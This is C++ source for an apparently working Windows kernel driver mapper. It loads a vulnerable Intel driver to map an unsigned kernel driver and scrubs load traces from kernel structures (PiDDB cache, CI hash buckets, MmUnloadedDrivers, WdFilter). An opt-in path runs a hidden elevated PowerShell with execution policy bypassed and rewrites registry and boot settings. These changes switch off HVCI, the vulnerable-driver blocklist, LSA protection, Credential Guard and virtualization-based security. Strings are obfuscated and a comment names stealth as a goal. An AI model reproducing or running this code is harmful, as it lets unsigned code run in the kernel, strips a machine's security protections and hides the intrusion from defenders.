#include <impl/include.hxx>
#include <channel/channel_protocol.hxx>
#include <shellapi.h>

#include <cstring>
#include <fstream>
#include <sstream>

/* The trace cleanup rewrites kernel structures: the PiDDB cache table and its
 * lookup entry, the CI hash bucket list, the MmUnloadedDrivers entry name and
 * the WdFilter driver list. Those are the only kernel-structure edits this tool
 * performs, and they are the suspected trigger for the periodic 0x109
 * CRITICAL_STRUCTURE_CORRUPTION bugchecks. It stays enabled by default; put
 * "cleanup=0" in a kd2.cfg beside this executable to disable it for an A/B
 * test without rebuilding. Mapping itself never needs the cleanup. */
static bool kd2_cleanup_enabled( )
{
	wchar_t path[ MAX_PATH ]{};
	if ( !GetModuleFileNameW( nullptr, path, MAX_PATH ) )
		return true;
	std::wstring directory( path );
	const std::size_t slash = directory.find_last_of( L"\\/" );
	if ( slash == std::wstring::npos )
		return true;
	directory.resize( slash + 1 );
	std::ifstream config( directory + L"kd2.cfg" );
	if ( !config )
		return true;
	std::string line;
	while ( std::getline( config, line ) )
	{
		if ( line.empty( ) || line[ 0 ] == ';' || line[ 0 ] == '#' )
			continue;
		if ( line.find( "cleanup=0" ) != std::string::npos )
			return false;
	}
	return true;
}

// Mapper entry point. Legacy channel-handshake blocks are inactive.

bool callback( ULONG64* param_one, ULONG64* param_two, ULONG64 allocation_pointer, ULONG64 allocation_size )
{
	UNREFERENCED_PARAMETER( param_two );
	UNREFERENCED_PARAMETER( allocation_size );
	/* Legacy channel-handshake update is inactive. */
	return true;
};

std::wstring get_exe_directory( void );

std::wstring get_channel_directory( void )
{
	wchar_t temp_path[ MAX_PATH ]{};
	const DWORD length = GetTempPathW( MAX_PATH, temp_path );
	if ( !length || length >= MAX_PATH )
		return get_exe_directory( );
	std::wstring directory( temp_path );
	if ( !directory.empty( ) && directory.back( ) != L'\\' && directory.back( ) != L'/' )
		directory += L'\\';
	directory += skCrypt( L"zxmapper" );
	std::filesystem::create_directories( directory );
	return directory;
};

bool write_channel_session( const channel::map_handshake& handshake )
{
	/* Legacy channel session-file serialization is inactive. */
};

std::wstring get_exe_directory( void )
{
	wchar_t path[ MAX_PATH ];
	GetModuleFileNameW( NULL, path, MAX_PATH );
	return std::filesystem::path( path ).parent_path( );
};

static void configure_ci_policy( )
{
	HKEY key{};
	if ( RegOpenKeyExW( HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\CI\\Policy", 0, KEY_SET_VALUE, &key ) == ERROR_SUCCESS )
	{
		DWORD val = 0;
		RegSetValueExW( key, L"VerifiedAndReputablePolicyState", 0, REG_DWORD, reinterpret_cast<const BYTE*>( &val ), sizeof( val ) );
		RegCloseKey( key );
	}

	wchar_t ps_params[] = L"-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "
		L"\"try { Set-ItemProperty -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\CI\\Policy' -Name 'VerifiedAndReputablePolicyState' -Type DWord -Value 0 } catch {}; "
		L"try { Set-MpPreference -EnableVulnerableDriverBlocklist $false } catch {}; "
		L"try { '' | citool.exe -r } catch {}\"";

	SHELLEXECUTEINFOW sei{ sizeof( sei ) };
	sei.fMask = SEE_MASK_NOCLOSEPROCESS;
	sei.lpVerb = L"runas";
	sei.lpFile = L"powershell.exe";
	sei.lpParameters = ps_params;
	sei.nShow = SW_HIDE;
	if ( ShellExecuteExW( &sei ) && sei.hProcess )
	{
		WaitForSingleObject( sei.hProcess, 15000 );
		CloseHandle( sei.hProcess );
	}
}

struct RegDwordCheck {
	HKEY root;
	const wchar_t* subkey;
	const wchar_t* value_name;
	DWORD expected_val;
};

static const RegDwordCheck REQUIRED_SECURITY_SETTINGS[] = {
	{ HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\HypervisorEnforcedCodeIntegrity", L"Enabled", 0 },
	{ HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\KernelShadowStacks", L"Enabled", 0 },
	{ HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\CI\\Config", L"VulnerableDriverBlocklistEnable", 0 },
	{ HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows\\DeviceGuard", L"EnableVulnerableDriverBlocklist", 0 },
	{ HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Lsa", L"RunAsPPL", 0 },
	{ HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Lsa", L"RunAsPPLBoot", 0 },
	{ HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows\\System", L"RunAsPPL", 0 },
	{ HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\SystemGuard", L"Enabled", 0 },
	{ HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows\\DeviceGuard", L"ConfigureSystemGuardLaunch", 2 },
	{ HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard", L"LsaCfgFlags", 0 },
	{ HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows\\DeviceGuard", L"LsaCfgFlags", 0 },
	{ HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard", L"EnableVirtualizationBasedSecurity", 0 },
	{ HKEY_LOCAL_MACHINE, L"SOFTWARE\\Policies\\Microsoft\\Windows\\DeviceGuard", L"EnableVirtualizationBasedSecurity", 0 }
};

static bool is_reg_dword_ok( HKEY root, const wchar_t* subkey, const wchar_t* val_name, DWORD expected )
{
	HKEY key{};
	if ( RegOpenKeyExW( root, subkey, 0, KEY_READ | KEY_WOW64_64KEY, &key ) != ERROR_SUCCESS )
		return false;
	DWORD type = 0, data = 0, size = sizeof( data );
	LSTATUS st = RegQueryValueExW( key, val_name, nullptr, &type, reinterpret_cast<LPBYTE>( &data ), &size );
	RegCloseKey( key );
	if ( st != ERROR_SUCCESS || type != REG_DWORD )
		return false;
	return data == expected;
}

static bool set_reg_dword_val( HKEY root, const wchar_t* subkey, const wchar_t* val_name, DWORD val )
{
	HKEY key{};
	if ( RegCreateKeyExW( root, subkey, 0, nullptr, REG_OPTION_NON_VOLATILE, KEY_WRITE | KEY_WOW64_64KEY, nullptr, &key, nullptr ) != ERROR_SUCCESS )
		return false;
	LSTATUS st = RegSetValueExW( key, val_name, 0, REG_DWORD, reinterpret_cast<const BYTE*>( &val ), sizeof( val ) );
	RegCloseKey( key );
	return st == ERROR_SUCCESS;
}

static bool is_hypervisor_launch_type_off( )
{
	if ( is_reg_dword_ok( HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard", L"HypervisorLaunchTypeConfigured", 1 ) )
		return true;

	HANDLE read_pipe = NULL, write_pipe = NULL;
	SECURITY_ATTRIBUTES sa{ sizeof( sa ), NULL, TRUE };
	if ( !CreatePipe( &read_pipe, &write_pipe, &sa, 0 ) )
		return false;
	SetHandleInformation( read_pipe, HANDLE_FLAG_INHERIT, 0 );

	STARTUPINFOW si{ sizeof( si ) };
	si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
	si.wShowWindow = SW_HIDE;
	si.hStdOutput = write_pipe;
	si.hStdError = write_pipe;

	PROCESS_INFORMATION pi{};
	wchar_t cmd[] = L"bcdedit.exe";
	bool is_off = false;

	if ( CreateProcessW( nullptr, cmd, nullptr, nullptr, TRUE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi ) )
	{
		CloseHandle( write_pipe );
		write_pipe = NULL;

		char buf[ 4096 ]{};
		DWORD bytes_read = 0;
		std::string output;
		while ( ReadFile( read_pipe, buf, sizeof( buf ) - 1, &bytes_read, nullptr ) && bytes_read > 0 )
		{
			buf[ bytes_read ] = '\0';
			output += buf;
		}
		WaitForSingleObject( pi.hProcess, 5000 );
		CloseHandle( pi.hThread );
		CloseHandle( pi.hProcess );

		std::string lower = output;
		for ( char& c : lower ) c = static_cast<char>( tolower( static_cast<unsigned char>( c ) ) );
		size_t p = lower.find( "hypervisorlaunchtype" );
		if ( p != std::string::npos )
		{
			size_t endp = lower.find_first_of( "\r\n", p );
			std::string line = ( endp != std::string::npos ) ? lower.substr( p, endp - p ) : lower.substr( p );
			if ( line.find( "off" ) != std::string::npos )
			{
				is_off = true;
				set_reg_dword_val( HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard", L"HypervisorLaunchTypeConfigured", 1 );
			}
		}
	}
	if ( write_pipe ) CloseHandle( write_pipe );
	if ( read_pipe ) CloseHandle( read_pipe );
	return is_off;
}

static void set_hypervisor_launch_type_off( )
{
	STARTUPINFOW si{ sizeof( si ) };
	si.dwFlags = STARTF_USESHOWWINDOW;
	si.wShowWindow = SW_HIDE;
	PROCESS_INFORMATION pi{};
	wchar_t cmd[] = L"bcdedit.exe /set hypervisorlaunchtype off";
	if ( CreateProcessW( nullptr, cmd, nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi ) )
	{
		WaitForSingleObject( pi.hProcess, 10000 );
		CloseHandle( pi.hThread );
		CloseHandle( pi.hProcess );
	}
	set_reg_dword_val( HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard", L"HypervisorLaunchTypeConfigured", 1 );
}

static bool ensure_system_security_configured( )
{
	bool already_clean = true;
	for ( const auto& item : REQUIRED_SECURITY_SETTINGS )
	{
		if ( !is_reg_dword_ok( item.root, item.subkey, item.value_name, item.expected_val ) )
		{
			already_clean = false;
			break;
		}
	}
	if ( already_clean && !is_hypervisor_launch_type_off( ) )
		already_clean = false;

	if ( already_clean )
		return true;

	for ( const auto& item : REQUIRED_SECURITY_SETTINGS )
		set_reg_dword_val( item.root, item.subkey, item.value_name, item.expected_val );

	set_hypervisor_launch_type_off( );
	return false;
}

int main( int argc, char* argv[] )
{
	// --auto: no pause. --fix-security: opt-in noisy CI/HVCI/VDB/LSA/bcdedit tweaks (off by default for stealth).
	bool auto_mode = false;
	bool fix_security = false;
	for ( int i = 1; i < argc; ++i )
	{
		if ( !argv[ i ] ) continue;
		if ( std::strcmp( argv[ i ], skCrypt( "--auto" ) ) == 0 ) auto_mode = true;
		if ( std::strcmp( argv[ i ], skCrypt( "--fix-security" ) ) == 0 ) fix_security = true;
	}
	// --auto: no pause. Keep logs enabled so parent loader can capture failure diagnostics via pipe.
	if ( fix_security )
	{
		configure_ci_policy( );
		if ( !ensure_system_security_configured( ) )
		{
			util::log_error( skCrypt( "System configured. Please restart your PC and load again." ) );
			if ( !auto_mode )
				std::cin.get( );
			return 1;
		}
	}
	if ( !NT_SUCCESS( intel_driver::load( ) ) )
	{
		util::log_error( skCrypt( "Vulnerable driver load failed" ) );
		if ( !auto_mode )
			std::cin.get( );
		return 1;
	};
	util::log( skCrypt( "Vulnerable driver loaded" ) );
	if ( kd2_cleanup_enabled( ) )
	{
		intel_driver::cache_trace_cleanup_context( );
		util::log( skCrypt( "Cleaning driver traces" ) );
		// The CI hook call is disabled: patching ci.dll code was associated
		// with CRITICAL_STRUCTURE_CORRUPTION crashes on the tested build.
		intel_driver::perform_load_trace_cleanup( false );
	}
	else
		util::log( skCrypt( "Trace cleanup disabled by kd2.cfg" ) );
	std::wstring driver_path;
	std::wstring local_path = get_exe_directory( ) + std::wstring( skCrypt( L"\\kernel-mode.sys" ) );
	if ( std::filesystem::exists( local_path ) )
		driver_path = local_path;
	else
	{
		util::log_error( skCrypt( "kernel-mode.sys is missing" ) );
		if ( !auto_mode )
			std::cin.get( );
		intel_driver::unload( );
		return 1;
	};
	std::vector< uint8_t > raw_image;
	if ( !util::read_file_to_memory( driver_path, &raw_image ) )
	{
		util::log_error( skCrypt( "Failed to read driver image" ) );
		if ( !auto_mode )
			std::cin.get( );
		intel_driver::unload( );
		return 1;
	};
	mapper::allocation_mode mode = mapper::allocation_mode::allocate_independent_pages;
	std::uint32_t client_pid = GetCurrentProcessId( );
	/* Legacy channel target-file and handshake setup is inactive. */
	util::log( skCrypt( "Mapping kernel driver" ) );
	NTSTATUS exit_code = 0;
	const ULONG64 mapped_base = mapper::map_driver(
		raw_image.data( ),
		0, // No channel-handshake pointer is passed.
		0,
		false,
		true,
		mode,
		false,
		callback,
		&exit_code );
	if ( !mapped_base )
	{
		util::log_error( skCrypt( "map_driver failed" ) );
		if ( !auto_mode )
			std::cin.get( );
		intel_driver::unload( );
		return 1;
	};
	{
		std::ostringstream stream;
		stream << skCrypt( "DriverEntry " ) << util::ntstatus_to_string( exit_code ) << skCrypt( " (0x" ) << std::hex << exit_code << std::dec << ')';
		util::log( stream.str( ) );
    };
	/* Legacy channel session logging is inactive. */
	if ( kd2_cleanup_enabled( ) )
	{
		util::log( skCrypt( "Cleaning driver traces" ) );
		intel_driver::cache_trace_cleanup_context( );
		intel_driver::perform_load_trace_cleanup( false );
	}
	else
		util::log( skCrypt( "Trace cleanup disabled by kd2.cfg" ) );
	const NTSTATUS unload_status = intel_driver::unload( );
	if ( !NT_SUCCESS( unload_status ) )
	{
		std::ostringstream stream;
		stream << skCrypt( "Vulnerable driver unload failed (0x" ) << std::hex << unload_status << std::dec << ')';
		util::log_error( stream.str( ) );
	}
	else
		util::log( skCrypt( "Vulnerable driver unloaded" ) );
	if ( intel_driver::is_running( ) )
		util::log_error( skCrypt( "Vulnerable driver is still active, restart or unload manually" ) );
	if ( !auto_mode )
		std::cin.get( );
	return 0;
};